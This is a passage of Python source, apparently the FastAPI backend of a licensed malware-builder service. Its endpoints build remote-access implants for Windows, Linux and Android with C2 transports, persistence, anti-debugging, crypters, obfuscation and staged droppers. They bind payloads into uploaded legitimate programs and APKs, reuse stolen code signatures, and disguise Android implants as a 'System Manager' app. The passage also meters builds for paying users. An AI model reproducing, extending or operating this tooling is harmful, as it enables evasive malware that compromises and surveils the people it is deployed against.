import asyncio
import json as _json
import secrets
import tempfile
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

from fastapi import APIRouter, File, HTTPException, Request, UploadFile
from fastapi.responses import FileResponse, JSONResponse
from pydantic import BaseModel

from ..codegen import APK_DONOR_DIR, ICON_DIR, DONOR_DIR, TROJAN_DIR, _extract_signature, analyze_pe_imports, build, get_output_dir, has_osslsigncode
from ..codegen.catalog import MODULE_CATALOG
from ..codegen.constants import has_ollvm, has_covirt, has_musl, has_osxcross
from .. import database as db
from ..state import (
    register_transport_key, register_http_auth_token, revoke_http_auth_token,
    get_request_user_id, is_admin, SERVER_DOMAIN, get_server_domain,
    server_sign_keys, tcp_sign_keys,
)
from ..audit import log_action
from ..http_utils import request_json

router = APIRouter()

_executor = ThreadPoolExecutor(max_workers=4)


class TargetConfig(BaseModel):
    os: str   = "windows"
    arch: str = "x64"
    libc: str = "glibc"   # "glibc" or "musl" (Linux only)


class PeCrypterOpts(BaseModel):
    hidden: bool             = True
    sleep_check: bool        = True
    loader_sleep_obf: bool   = False
    loader_legit_calls: bool = False
    sleep_ms: int            = 0       # 0 = randomize automatically
    staged: bool             = False   # staged dropper: no embedded payload, downloads from C2
    loader_type: str         = "basic" # "basic", "hellsgate", or "zig"


class ObfuscationConfig(BaseModel):
    ollvm: bool             = False
    cfg_flatten: bool       = True
    bogus_cf: bool          = True
    substitution: bool      = True
    string_obf: bool        = True
    vm_protect: bool        = False
    api_hashing: bool       = False
    pe_crypter: bool        = False
    pe_crypter_opts: PeCrypterOpts = PeCrypterOpts()
    string_encryption: bool = False
    junk_code: bool         = False
    control_flow: bool      = False
    r8: bool                = False
    resource_obf: bool      = False


class ExecutionConfig(BaseModel):
    entry_point: str      = "main"
    persistence: bool     = False
    output_format: str    = "exe"
    static_link: bool     = False
    hidden: bool          = False
    request_admin: bool   = False
    linux_anti_debug: bool = True   # ptrace/TracerPid/timing checks (Linux)
    linux_harden: bool     = True   # strip + remove .comment/.note sections (Linux)


class Capability(BaseModel):
    name: str
    runs_in_loop: bool = True
    model_config = {"extra": "allow"}


class DisguiseConfig(BaseModel):
    version_info: dict      = {}
    manifest: bool          = True
    uac_level: str          = "asInvoker"
    icon_id: str            = ""
    signature_donor: str    = ""
    pad_size_mb: int        = 0


class TrojanConfig(BaseModel):
    technique: str = ""
    legit_exe_id: str = ""
    proxy_dll: str = ""
    proxy_exports: list[str] = []
    sacrificial_process: str = "svchost.exe"
    self_delete: bool = True


class AndroidConfig(BaseModel):
    package: str    = "com.android.system.manager"
    app_label: str  = "System Manager"
    notif_title: str = "System Service"
    notif_text: str  = "Running"
    ndk: bool       = False
    anti_debug: bool = True
    dex_encrypt: bool = False
    dex_staged: bool = False
    dex_stage_url: str = ""
    cover_template: str = ""
    trojan_bind: bool   = False
    trojan_apk_id: str  = ""
    perm_strategy: str  = "aggressive"
    accessibility: bool = False


class OfflineBufferConfig(BaseModel):
    enabled: bool      = False
    max_mb: int        = 50
    path_windows: str  = ""
    path_linux: str    = ""


class P2PConfig(BaseModel):
    listen_port: int       = 0       # parent mode: port to accept child connections on
    parent_host: str       = ""      # child mode: LAN IP of parent implant
    parent_port: int       = 0       # child mode: port on parent implant
    parent_session_id: str = ""      # child mode: session ID of parent (for topology)
    peer_key: str          = ""      # 16-byte shared AES-128 key (hex); auto-generated if blank


def _profile_text(value, limit: int) -> str:
    """One header value, safe for a C string and a shell single-quoted argument."""
    s = str(value or "")
    s = s.replace("\r", " ").replace("\n", " ").replace("\0", "")
    s = s.replace("'", "").replace('"', "")
    return s[:limit]


def clean_http_profile(hp: dict | None) -> dict:
    """Keep a profile the server can answer.

    A URI it does not serve would lose sessions, so unknown paths fall back to
    the full set. Header names are stripped to letters and dashes so a stray
    newline cannot inject a second header.
    """
    hp = dict(hp or {})
    if not hp:
        return {}
    uris = [u for u in (hp.get("uris") or []) if u in HTTP_PROFILE_URIS]
    hp["uris"] = uris or list(HTTP_PROFILE_URIS)
    if hp.get("body_encoding") not in ("raw", "base64"):
        hp["body_encoding"] = "raw"
    hp["user_agent"] = _profile_text(hp.get("user_agent"), 200)
    hp["cookie"] = _profile_text(hp.get("cookie"), 300)
    clean = {}
    for k, v in (hp.get("headers") or {}).items():
        k = str(k)
        if k and all(c.isalnum() or c == "-" for c in k):
            clean[k] = _profile_text(v, 200)
    hp["headers"] = clean
    return hp


class HttpProfile(BaseModel):
    """Shape of the HTTP traffic a build sends, per build.

    ``uris`` rotates the report path over a set the server also answers, so one
    build does not always post to the same place. ``body_encoding`` "base64"
    makes the body opaque to a plain-text inspector; the server decodes it.
    """
    uris: list[str] = []
    user_agent: str = ""
    cookie: str = ""
    headers: dict[str, str] = {}
    body_encoding: str = "raw"


# Paths the server answers in place of /api/report, so a rotation still lands.
HTTP_PROFILE_URIS = ("/api/report", "/api/sync", "/api/telemetry", "/api/v1/collect")


class FallbackTransport(BaseModel):
    type: str
    host: str       = ""
    port: int       = 0
    http_port: int  = 0
    dns_domain: str = ""
    dns_server: str = ""
    smb_host: str   = ""
    smb_pipe: str   = "grvt"
    dd_url: str     = ""
    dd_key: str     = ""


class BuildRequest(BaseModel):
    name: str               = "implant"
    transport: str          = "tcp"
    fallback_transports: list[FallbackTransport] = []
    auto_fallback: bool     = False  # fill the fallbacks from the gate plan
    dns_camouflage: bool    = False  # random + CDN-looking DNS labels
    http_profile: HttpProfile | None = None
    failover_limit: int     = 3
    http_auth_token: str    = ""
    c2_host: str            = "10.0.0.1"
    c2_port: int            = 4444
    c2_exfil_port: int      = 4445
    http_port: int          = 8443
    dns_domain: str         = ""
    dns_server: str         = ""
    dns_port: int           = 53
    ws_port: int            = 8765
    smb_host: str           = ""
    smb_pipe: str           = "grvt"
    deaddrop_url: str       = ""
    deaddrop_key: str       = ""
    saas_provider: str      = "worker"   # worker | notion | calendar
    saas_base_url: str      = ""
    saas_token: str         = ""
    saas_channel: str       = "default"
    saas_poll_max: int      = 6
    saas_poll_seconds: int  = 5
    sleep_interval: int     = 500
    jitter_percent: int     = 0
    kill_date: str          = ""
    sms_cmd_whitelist: list[str] = []
    target: TargetConfig    = TargetConfig()
    capabilities: list[Capability] = []
    obfuscation: ObfuscationConfig = ObfuscationConfig()
    execution: ExecutionConfig     = ExecutionConfig()
    disguise: DisguiseConfig | None = None
    trojan: TrojanConfig | None = None
    android: AndroidConfig | None = None
    offline_buffer: OfflineBufferConfig = OfflineBufferConfig()
    offline_mode: bool = False
    p2p: P2PConfig | None = None


def _codesign_is_active() -> bool:
    from ..server_config import get as _cfg_get
    from pathlib import Path as _Path
    if not _cfg_get("codesign_enabled"):
        return False
    pfx = _cfg_get("codesign_pfx_path", "")
    return bool(pfx and _Path(pfx).exists() and has_osslsigncode())


@router.get("/api/build/restrictions")
async def build_restrictions(request: Request):
    admin = is_admin(request)
    if admin:
        return {"admin": True, "forced_transport": None, "forced_host": None,
                "forced_port": None, "hidden_fields": [], "permissions": None,
                "quotas": None}

    user_id = get_request_user_id(request)
    custom_domain = None
    perms = None
    quotas = None
    if user_id:
        user = await db.get_user_by_id(user_id)
        custom_domain = user.get("custom_domain") if user else None
        perms = await db.get_user_permissions(user_id)
        from ..permissions import get_build_counts
        from ..state import shell_sessions
        total_builds, today_builds = await get_build_counts(user_id)
        active_sessions = sum(1 for s in shell_sessions.values()
                              if getattr(s, "user_id", None) == user_id)
        quotas = {
            "builds_used": total_builds,
            "builds_today": today_builds,
            "max_builds": perms.get("max_builds", 0) if perms else 0,
            "sessions_active": active_sessions,
            "max_sessions": perms.get("max_sessions", 0) if perms else 0,
        }

    host = custom_domain or await get_server_domain() or None
    return {
        "admin": False,
        "forced_transport": perms.get("forced_transport") if perms else None,
        "forced_host": None,
        "default_host": host,
        "forced_port": None,
        "hidden_fields": ["http_auth_token"],
        "permissions": perms,
        "quotas": quotas,
        "codesign_active":    _codesign_is_active(),
        "osxcross_available": {arch: has_osxcross(arch) for arch in ["x64", "arm64"]},
    }


@router.get("/api/ollvm/status")
async def ollvm_status():
    return {"available": has_ollvm()}


@router.post("/api/ollvm/setup")
async def ollvm_setup(request: Request):
    if not is_admin(request):
        raise HTTPException(403, "Admin only")
    if has_ollvm():
        return {"status": "already_installed"}
    import subprocess
    from ..codegen.constants import OLLVM_DIR
    OLLVM_DIR.parent.mkdir(parents=True, exist_ok=True)
    url = "https://github.com/aspect-build/gcc-toolchain/releases/download/ollvm-mingw/ollvm-mingw-x86_64-linux.tar.xz"
    try:
        subprocess.run(
            ["bash", "-c", f"cd {OLLVM_DIR.parent} && curl -fsSL {url} | tar xJ"],
            capture_output=True, text=True, timeout=300, check=True,
        )
    except subprocess.CalledProcessError as e:
        return {"status": "error", "stderr": e.stderr[:2000]}
    except subprocess.TimeoutExpired:
        return {"status": "error", "stderr": "Download timed out"}
    return {"status": "installed" if has_ollvm() else "error", "path": str(OLLVM_DIR)}


@router.get("/api/covirt/status")
async def covirt_status():
    return {"available": has_covirt()}


@router.post("/api/covirt/setup")
async def covirt_setup(request: Request):
    if not is_admin(request):
        raise HTTPException(403, "Admin only")
    if has_covirt():
        return {"status": "already_installed"}
    import subprocess
    from ..codegen.constants import COVIRT_DIR
    COVIRT_DIR.mkdir(parents=True, exist_ok=True)
    try:
        subprocess.run(
            ["bash", "-c",
             f"cd {COVIRT_DIR} && "
             "git clone --depth 1 https://github.com/dmaivel/covirt.git . && "
             "mkdir -p build && cd build && cmake .. -DCMAKE_BUILD_TYPE=Release && "
             "cmake --build . --config Release -j$(nproc)"],
            capture_output=True, text=True, timeout=300, check=True,
        )
    except subprocess.CalledProcessError as e:
        return {"status": "error", "stderr": e.stderr[:2000]}
    except subprocess.TimeoutExpired:
        return {"status": "error", "stderr": "Build timed out"}
    return {"status": "installed" if has_covirt() else "error", "path": str(COVIRT_DIR)}


# What the toolchain on this host can actually do. These are probes, not
# catalogue data, so they are added at request time.
_TOOLCHAIN_PROBES = {
    "ollvm_available": has_ollvm,
    "covirt_available": has_covirt,
    "musl_available": lambda: {a: has_musl(a) for a in ["x64", "x86", "aarch64", "armhf"]},
    "osxcross_available": lambda: {a: has_osxcross(a) for a in ["x64", "arm64"]},
    "osslsigncode_available": has_osslsigncode,
    "codesign_active": _codesign_is_active,
}


@router.get("/api/modules")
async def list_modules():
    return {**MODULE_CATALOG,
            **{name: probe() for name, probe in _TOOLCHAIN_PROBES.items()}}


@router.post("/api/icon/upload")
async def upload_icon(file: UploadFile = File(...)):
    fname = Path(file.filename or "icon.ico").name
    if not fname.lower().endswith(".ico"):
        raise HTTPException(400, "Only .ico files accepted")
    icon_id = f"{secrets.token_hex(4)}_{fname}"
    dest = ICON_DIR / icon_id
    content = await file.read()
    if len(content) > 2 * 1024 * 1024:
        raise HTTPException(400, "Icon too large (max 2MB)")
    dest.write_bytes(content)
    return {"icon_id": icon_id, "size": len(content)}


@router.get("/api/icon/list")
async def list_icons():
    icons = []
    for p in sorted(ICON_DIR.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if p.is_file() and p.name.lower().endswith(".ico"):
            icons.append({"icon_id": p.name, "size": p.stat().st_size})
    return icons


@router.post("/api/donor/upload")
async def upload_donor(file: UploadFile = File(...)):
    fname = Path(file.filename or "donor.exe").name
    donor_id = f"{secrets.token_hex(4)}_{fname}"
    dest = DONOR_DIR / donor_id
    content = await file.read()
    if len(content) > 50 * 1024 * 1024:
        raise HTTPException(400, "File too large (max 50MB)")
    dest.write_bytes(content)
    sig = _extract_signature(dest)
    if sig:
        (DONOR_DIR / (donor_id + ".sig")).write_bytes(sig)
        return {"donor_id": donor_id, "size": len(content),
                "sig_size": len(sig), "signed": True}
    else:
        dest.unlink(missing_ok=True)
        raise HTTPException(400, "No Authenticode signature found in this binary")


@router.post("/api/admin/codesign/upload")
async def upload_codesign_pfx(file: UploadFile = File(...), request: Request = None):
    if not is_admin(request):
        raise HTTPException(403, "Admin only")
    fname = Path(file.filename or "codesign.pfx").name
    if not fname.lower().endswith(".pfx"):
        raise HTTPException(400, "Only .pfx files accepted")
    content = await file.read()
    if len(content) > 10 * 1024 * 1024:
        raise HTTPException(400, "PFX too large (max 10MB)")

    from ..server_config import get_config, update_config_keys
    cfg = await get_config()
    codesign_dir = get_output_dir().parent / "codesign"
    codesign_dir.mkdir(parents=True, exist_ok=True)
    pfx_path = codesign_dir / "codesign.pfx"
    pfx_path.write_bytes(content)

    await update_config_keys(codesign_pfx_path=str(pfx_path))
    admin_id = getattr(request.state, "user_id", None) if request else None
    from ..audit import log_action
    await log_action(admin_id, "codesign_pfx_upload", {"filename": fname, "size": len(content)})
    return {"ok": True, "path": str(pfx_path), "size": len(content)}


@router.get("/api/admin/codesign/status")
async def codesign_status(request: Request):
    if not is_admin(request):
        raise HTTPException(403, "Admin only")
    from ..server_config import get_config
    cfg = await get_config()
    pfx_path = cfg.get("codesign_pfx_path", "")
    return {
        "osslsigncode_available": has_osslsigncode(),
        "codesign_enabled": cfg.get("codesign_enabled", False),
        "pfx_uploaded": bool(pfx_path and Path(pfx_path).exists()),
        "timestamp_url": cfg.get("codesign_timestamp_url", ""),
    }


@router.get("/api/donor/list")
async def list_donors():
    donors = []
    for p in sorted(DONOR_DIR.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if p.is_file() and not p.name.endswith(".sig"):
            sig_p = DONOR_DIR / (p.name + ".sig")
            donors.append({
                "donor_id": p.name,
                "size": p.stat().st_size,
                "sig_size": sig_p.stat().st_size if sig_p.exists() else 0,
            })
    return donors


@router.post("/api/trojan/upload")
async def upload_trojan_exe(file: UploadFile = File(...)):
    fname = Path(file.filename or "legit.exe").name
    if not fname.lower().endswith((".exe", ".dll")):
        raise HTTPException(400, "Only .exe/.dll files accepted")
    trojan_id = f"{secrets.token_hex(4)}_{fname}"
    dest = TROJAN_DIR / trojan_id
    content = await file.read()
    if len(content) > 200 * 1024 * 1024:
        raise HTTPException(400, "File too large (max 200MB)")
    dest.write_bytes(content)
    imports = analyze_pe_imports(dest)
    (TROJAN_DIR / (trojan_id + ".json")).write_text(_json.dumps(imports, indent=2))
    return {
        "trojan_id": trojan_id,
        "size": len(content),
        "imports": imports,
    }


@router.post("/api/trojan/analyze")
async def analyze_trojan(file: UploadFile = File(...)):
    content = await file.read()
    if len(content) > 200 * 1024 * 1024:
        raise HTTPException(400, "File too large (max 200MB)")
    with tempfile.NamedTemporaryFile(suffix=".exe", delete=False) as tmp:
        tmp.write(content)
        tmp_path = Path(tmp.name)
    try:
        imports = analyze_pe_imports(tmp_path)
    finally:
        tmp_path.unlink(missing_ok=True)
    if not imports:
        raise HTTPException(400, "Could not parse PE import table")
    return {"imports": imports}


@router.get("/api/trojan/list")
async def list_trojans():
    trojans = []
    for p in sorted(TROJAN_DIR.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if p.is_file() and not p.name.endswith(".json"):
            trojans.append({
                "trojan_id": p.name,
                "size": p.stat().st_size,
            })
    return trojans


@router.post("/api/android/donor/upload")
async def upload_apk_donor(file: UploadFile = File(...)):
    fname = Path(file.filename or "donor.apk").name
    if not fname.lower().endswith(".apk"):
        raise HTTPException(400, "Only .apk files accepted")
    content = await file.read()
    if len(content) > 200 * 1024 * 1024:
        raise HTTPException(400, "APK too large (max 200MB)")
    if content[:2] != b'PK':
        raise HTTPException(400, "Invalid APK (not a ZIP archive)")
    donor_id = f"{secrets.token_hex(4)}_{fname}"
    dest = APK_DONOR_DIR / donor_id
    dest.write_bytes(content)
    return {"donor_id": donor_id, "size": len(content), "filename": fname}


@router.get("/api/android/donor/list")
async def list_apk_donors():
    donors = []
    if not APK_DONOR_DIR.exists():
        return donors
    for p in sorted(APK_DONOR_DIR.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if p.is_file() and p.name.lower().endswith(".apk"):
            donors.append({"donor_id": p.name, "size": p.stat().st_size})
    return donors


_ADMIN_ONLY_MODULES = {"discord", "telegram"}

def _enforce_user_restrictions(config: dict, custom_domain: str | None = None):
    host = custom_domain or SERVER_DOMAIN
    if host and not config.get("c2_host"):
        config["c2_host"] = host
    caps = config.get("capabilities", [])
    config["capabilities"] = [c for c in caps if c.get("name") not in _ADMIN_ONLY_MODULES]
    for cap in config.get("capabilities", []):
        cap.pop("discord_webhook", None)
        cap.pop("telegram_token", None)
        cap.pop("telegram_chat_id", None)


async def _enforce_permissions(config: dict, user_id: str) -> str | None:
    from ..permissions import (
        get_blocked_modules, is_target_allowed,
        is_transport_allowed, is_format_allowed, check_build_count,
        check_feature_permission, apply_forced_settings,
        apply_forced_modules, apply_forced_obfuscation,
        get_build_counts,
    )
    from .. import database as db

    perms = await db.get_user_permissions(user_id)

    target = config.get("target", {})
    os_name = target.get("os", "windows")
    arch = target.get("arch", "x64")
    if not is_target_allowed(perms, os_name, arch):
        return f"Target not allowed: {os_name}/{arch}"

    transport = config.get("transport", "tcp")
    if not is_transport_allowed(perms, transport):
        return f"Transport not allowed: {transport}"
    for fb in config.get("fallback_transports", []):
        if not is_transport_allowed(perms, fb["type"]):
            return f"Fallback transport not allowed: {fb['type']}"

    c2_port = config.get("c2_port") or config.get("connection", {}).get("port")
    allowed_ports = perms.get("allowed_listener_ports", [])
    if allowed_ports and c2_port and int(c2_port) not in allowed_ports:
        return f"Port not allowed: {c2_port}"

    fmt = config.get("execution", {}).get("output_format", "exe")
    if not is_format_allowed(perms, fmt):
        return f"Output format not allowed: {fmt}"

    entry = config.get("execution", {}).get("entry_point", "main")
    allowed_entries = perms.get("allowed_entry_points", [])
    if allowed_entries and entry not in allowed_entries:
        return f"Entry point not allowed: {entry}"

    cap_names = [c["name"] for c in config.get("capabilities", [])]
    blocked = get_blocked_modules(perms, cap_names)
    if blocked:
        return f"Modules not allowed: {', '.join(blocked)}"

    if config.get("trojan") and not check_feature_permission(perms, "trojan"):
        return "Trojan binding not allowed"
    if (config.get("android") or {}).get("trojan_bind") and not check_feature_permission(perms, "trojan"):
        return "Trojan binding not allowed"

    obf = config.get("obfuscation", {})
    if obf.get("pe_crypter") and not check_feature_permission(perms, "crypter"):
        return "PE crypter not allowed"

    if config.get("disguise") and not check_feature_permission(perms, "disguise"):
        return "Disguise not allowed"

    total_builds, today_builds = await get_build_counts(user_id)
    err = check_build_count(perms, total_builds)
    if err:
        return err

    apply_forced_settings(perms, config)

    config["capabilities"] = apply_forced_modules(perms, config.get("capabilities", []))

    if "obfuscation" in config:
        config["obfuscation"] = apply_forced_obfuscation(perms, config.get("obfuscation", {}))

    return None


async def _evaluate_build_policy(config: dict, user_id: str | None) -> tuple[str | None, list[str]]:
    """Return (block_msg | None, [warn_msgs]). block_msg is set if any enabled blocking rule matches."""
    try:
        rules = await db.get_build_policy_rules(enabled_only=True)
        user_tier = None
        if user_id:
            lic = await db.get_license_for_user(user_id)
            user_tier = lic.get("tier") if lic else None

        obfusc = config.get("obfuscation") or {}
        flat = {
            "target_os":   config.get("target_os") or (config.get("target") or {}).get("os", ""),
            "transport":   config.get("transport", ""),
            "arch":        config.get("arch", ""),
            "format":      config.get("format", ""),
            "loader_type": config.get("loader_type", ""),
            "pe_crypter":  str(bool(obfusc.get("pe_crypter"))).lower(),
            "api_hashing": str(bool(obfusc.get("api_hashing"))).lower(),
            "ollvm":       str(bool(obfusc.get("ollvm"))).lower(),
            "vm_protect":  str(bool(obfusc.get("vm_protect"))).lower(),
            "kill_date":   str(config.get("kill_date") or ""),
            "sleep":       str(config.get("sleep") or ""),
        }

        warns = []
        for rule in rules:
            tiers = _json.loads(rule.get("tiers_json") or "[]")
            if tiers and user_tier and user_tier not in tiers:
                continue
            conditions = _json.loads(rule.get("condition_json") or "[]")
            if _rule_conditions_match(conditions, flat):
                msg = rule.get("msg") or f"Build policy rule '{rule['name']}' violated."
                if rule["action"] == "block":
                    return msg, warns
                else:
                    warns.append(msg)
        return None, warns
    except Exception:
        return None, []


def _rule_conditions_match(conditions: list, flat: dict) -> bool:
    for cond in conditions:
        field = cond.get("field", "")
        op = cond.get("op", "eq")
        value = str(cond.get("value", ""))
        actual = flat.get(field, "")
        if op == "eq" and actual != value:
            return False
        elif op == "ne" and actual == value:
            return False
        elif op == "contains" and value.lower() not in actual.lower():
            return False
        elif op == "is_null" and actual not in ("", "None", "null"):
            return False
        elif op == "is_not_null" and actual in ("", "None", "null"):
            return False
    return True


@router.post("/api/build")
async def build_implant(req: BuildRequest, request: Request):
    user_id = get_request_user_id(request)
    admin = is_admin(request)
    config = req.model_dump()

    config["http_profile"] = clean_http_profile(config.get("http_profile"))

    # Ask the gate plan for the fallback list: gates that answer a probe come
    # first, dead ones stay out. Only when the operator asked for it and did not
    # name fallbacks by hand.
    if config.get("auto_fallback") and not config.get("fallback_transports") and user_id:
        try:
            from .. import gate_plan
            _gates = await db.get_gates_for_user(user_id)
            _probes = await gate_plan.probe_all(_gates)
            _plan = gate_plan.build_plan(
                _gates, _probes,
                limit=int(config.get("failover_limit") or 3),
                transport=config.get("transport", "tcp"))
            config["fallback_transports"] = gate_plan.plan_to_fallbacks(_plan, config.get("transport", "tcp"))
            config["gate_plan"] = [
                {"gate_id": p["gate_id"], "host": p["host"], "port": p["port"], "state": p["state"]}
                for p in _plan
            ]
        except Exception as exc:  # a plan must never stop a build
            config["gate_plan"] = []
            config["gate_plan_error"] = str(exc)[:200]

    primary = config.get("transport", "tcp")
    fallbacks = config.get("fallback_transports", [])
    all_transports = [primary] + [fb["type"] for fb in fallbacks if fb["type"] != primary]
    config["transports"] = all_transports

    if not admin:
        if not user_id:
            return JSONResponse({"error": "Not authenticated", "status": "error"}, status_code=401)
        if not await db.is_license_active(user_id):
            return JSONResponse({"error": "Active subscription required. Contact the operator to get a license.", "status": "error"}, status_code=403)
        user_data = await db.get_user_by_id(user_id)
        custom_domain = user_data.get("custom_domain") if user_data else None
        _enforce_user_restrictions(config, custom_domain=custom_domain)


        perm_error = await _enforce_permissions(config, user_id)
        if perm_error:
            return JSONResponse({"error": perm_error, "status": "error"}, status_code=403)

    # Evaluate build policy rules (applies to all users including admins)
    _policy_block, _policy_warn = await _evaluate_build_policy(config, user_id)
    if _policy_block:
        return JSONResponse({"error": _policy_block, "status": "error", "policy_block": True}, status_code=403)

    if (config.get("target") or {}).get("os") == "android":
        from ..codegen.android_compiler import build_android
        if config.get("transport") in ("http", "ws"):
            if not config.get("http_auth_token"):
                config["http_auth_token"] = secrets.token_urlsafe(24)
            if config.get("transport") == "http":
                host = config.get("c2_host", "")
                port = config.get("http_port", 8443)
                if host.startswith("http://") or host.startswith("https://"):
                    config["http_base_url"] = host.rstrip("/")
                else:
                    config["http_base_url"] = f"https://{host}" if port in (443, 8443) else f"https://{host}:{port}"
        result = await asyncio.to_thread(build_android, config, config.get("name", "implant"))
        key_hex = config.get("transport_key_hex")
        if key_hex:
            register_transport_key(key_hex)
        if config.get("http_auth_token"):
            register_http_auth_token(config["http_auth_token"], user_id)
        if result.get("status") == "success":
            result["binary"] = result.get("apk")
            await _record_build(result, config, user_id)
        return _build_response(result, admin)

    # Every relay transport posts to /api/report, and that endpoint needs a build
    # token. Without it the relay gets 404 and the session is lost.
    _relay_transports = {"http", "ws", "icmp", "dns", "smb", "deaddrop", "saas"}
    _used = set(config.get("transports") or [config.get("transport", "tcp")])
    if (_used & _relay_transports) and not config.get("http_auth_token"):
        config["http_auth_token"] = secrets.token_urlsafe(24)
    result = await asyncio.to_thread(build, config)
    # Show which gates the failover list came from, so the operator can tell a
    # probe result from a hand-written list.
    if config.get("gate_plan") or config.get("gate_plan_error"):
        result["gate_plan"] = config.get("gate_plan", [])
        if config.get("gate_plan_error"):
            result["gate_plan_error"] = config["gate_plan_error"]
        result["fallbacks"] = config.get("fallback_transports", [])

    key_hex = config.get("transport_key_hex")
    if key_hex:
        register_transport_key(key_hex)
    token = config.get("http_auth_token", "")
    register_http_auth_token(token, user_id)

    build_id = result.get("build_id", "")
    sign_pem_file = get_output_dir() / build_id / ".server_sign_privkey.pem" if build_id else None
    if sign_pem_file and sign_pem_file.exists():
        pem = sign_pem_file.read_text().strip()
        if pem:
            if token:
                server_sign_keys[token] = pem
            if key_hex and len(key_hex) == 64:
                tcp_sign_keys[bytes.fromhex(key_hex)[:4]] = pem

    if result.get("status") == "success":
        # Re-scan the build dir and pick the largest binary — this ensures the
        # download link matches what the builds table shows (covirt/crypter can
        # leave multiple .exe files; we always want the final deliverable).
        build_id_str = result.get("build_id", "")
        if build_id_str:
            build_dir_path = get_output_dir() / build_id_str
            exe_files = [
                f for f in build_dir_path.iterdir()
                if f.suffix in (".exe", ".dll", ".bin", ".apk")
                and f.stem not in ("raw_implant", "unsigned")
                and ".covirt" not in f.stem
            ] if build_dir_path.exists() else []
            if exe_files:
                best = sorted(exe_files, key=lambda f: f.stat().st_size, reverse=True)[0]
                result["binary"] = best.name
                result["binary_size"] = best.stat().st_size

        await _record_build(result, config, user_id)
        await log_action(user_id or "anonymous", "build_create",
                         {"build_id": result.get("build_id"), "name": config.get("name")})
        if user_id:
            _u = await db.get_user_by_id(user_id)
            _uname = _u["username"] if _u else user_id
            from ..webhooks import notify_new_build
            asyncio.ensure_future(notify_new_build(
                username=_uname,
                build_name=config.get("name", "implant"),
                target_os=(config.get("target") or {}).get("os", ""),
                transport=config.get("transport", ""),
            ))

    return _build_response(result, admin)


def _sanitize_build_error(result: dict) -> dict:
    """Strip compiler stderr/details from build results returned to non-admin users."""
    if result.get("status") != "error":
        return result
    return {
        "status": "error",
        "error": "Build failed — contact the operator for details.",
        "build_id": result.get("build_id", ""),
    }


def _build_response(result: dict, admin: bool) -> JSONResponse:
    """Answer a build request with a status code that matches the outcome.

    A failed build used to answer 200 with an empty artifact list, so a script
    that only checked the status code saw a success. Success stays 200; a
    compile or template failure is 422 with the same body shape.
    """
    body = result if admin else _sanitize_build_error(result)
    ok = result.get("status") in ("success", "started", "generated", "compiled")
    if not ok:
        body.setdefault("error", "Build failed")
        # Compiler stderr stays with the operator; a user gets one plain line.
        errors = result.get("errors") or []
        if admin and errors and not body.get("errors"):
            body["errors"] = errors
    return JSONResponse(body, status_code=200 if ok else 422)


async def _record_build(result: dict, config: dict, user_id: str | None):
    if not user_id:
        return
    build_id = result.get("build_id", db.new_id())
    privkey_file = get_output_dir() / build_id / ".seal_privkey.pem"
    saas_privkey = privkey_file.read_text() if privkey_file.exists() else ""
    sign_privkey_file = get_output_dir() / build_id / ".server_sign_privkey.pem"
    sign_privkey = sign_privkey_file.read_text() if sign_privkey_file.exists() else ""
    await db.create_build(
        build_id=build_id,
        user_id=user_id,
        name=config.get("name", "implant"),
        config_json=_json.dumps({k: v.hex() if isinstance(v, (bytes, bytearray)) else v for k, v in config.items()}),
        build_token=config.get("http_auth_token", ""),
        transport_key_hex=config.get("transport_key_hex", ""),
        saas_privkey_pem=saas_privkey,
        server_sign_privkey_pem=sign_privkey,
    )


@router.get("/api/builds")
async def list_builds(request: Request):
    from ..state import http_auth_tokens
    user_id = get_request_user_id(request)
    admin = is_admin(request)
    filt_campaign = request.query_params.get("campaign_id") or None

    if user_id and not admin:
        db_builds = await db.get_builds_for_user(user_id)
        allowed_ids = {b["id"] for b in db_builds}
    else:
        db_builds = await db.get_all_builds()
        allowed_ids = None

    # Build a map of build_id -> campaign_id from DB rows
    db_campaign_map = {b["id"]: b.get("campaign_id") for b in db_builds}

    # If filtering by campaign, narrow allowed_ids to that campaign's builds
    if filt_campaign:
        # Unassigned builds (campaign_id=None) always pass through
        camp_build_ids = {b["id"] for b in db_builds if not b.get("campaign_id") or b.get("campaign_id") == filt_campaign}
        allowed_ids = camp_build_ids if allowed_ids is None else (allowed_ids & camp_build_ids)

    builds = []
    _odir = get_output_dir()
    if not _odir.exists():
        return {"builds": builds}
    for build_dir in sorted(_odir.iterdir(), key=lambda d: d.stat().st_mtime, reverse=True):
        if not build_dir.is_dir():
            continue
        if allowed_ids is not None and build_dir.name not in allowed_ids:
            continue
        cfg_file = build_dir / "build_config.json"
        if not cfg_file.exists():
            continue
        try:
            cfg = _json.loads(cfg_file.read_text())
        except Exception:
            continue
        token = cfg.get("http_auth_token") or ""
        exe_files = [f for f in build_dir.iterdir()
                     if f.suffix in (".exe", ".dll", ".bin", ".apk") and f.stem != "raw_implant" and f.stem != "unsigned"]
        binary = sorted(exe_files, key=lambda f: f.stat().st_size, reverse=True)[0] if exe_files else None
        modules_list = [c["name"] for c in (cfg.get("capabilities") or []) if isinstance(c, dict) and c.get("name")]
        builds.append({
            "build_id":    build_dir.name,
            "name":        cfg.get("name", "implant"),
            "transport":   cfg.get("transport", "tcp"),
            "c2_host":     cfg.get("c2_host", ""),
            "target_os":   (cfg.get("target") or {}).get("os", ""),
            "target_arch": (cfg.get("target") or {}).get("arch", ""),
            "modules":     modules_list,
            "binary":      binary.name if binary else None,
            "binary_size": binary.stat().st_size if binary else 0,
            "built_at":    int(cfg_file.stat().st_mtime),
            "http_token":  token,
            "token_active": token in http_auth_tokens,
            "campaign_id": db_campaign_map.get(build_dir.name),
        })
    return {"builds": builds}


async def _check_build_ownership(build_id: str, request: Request):
    if is_admin(request):
        return
    user_id = get_request_user_id(request)
    if not user_id:
        raise HTTPException(401, "Not authenticated")
    b = await db.get_build_by_id(build_id)
    if not b or b["user_id"] != user_id:
        raise HTTPException(404, "Build not found")


# The build directory also holds the RSA private keys (.seal_privkey.pem,
# .server_sign_privkey.pem), the generated C/Java source and build_config.json
# (which carries transport keys). None of those may leave the server, so the
# download route refuses them. Binaries have no extension on Linux and macOS,
# which is why this is a deny list and not an allow list.
BLOCKED_DOWNLOAD_EXTENSIONS = {
    ".pem", ".key", ".der", ".p12", ".pfx", ".crt", ".cer",
    ".c", ".h", ".o", ".a", ".so",
    ".java", ".j2", ".xml", ".gradle",
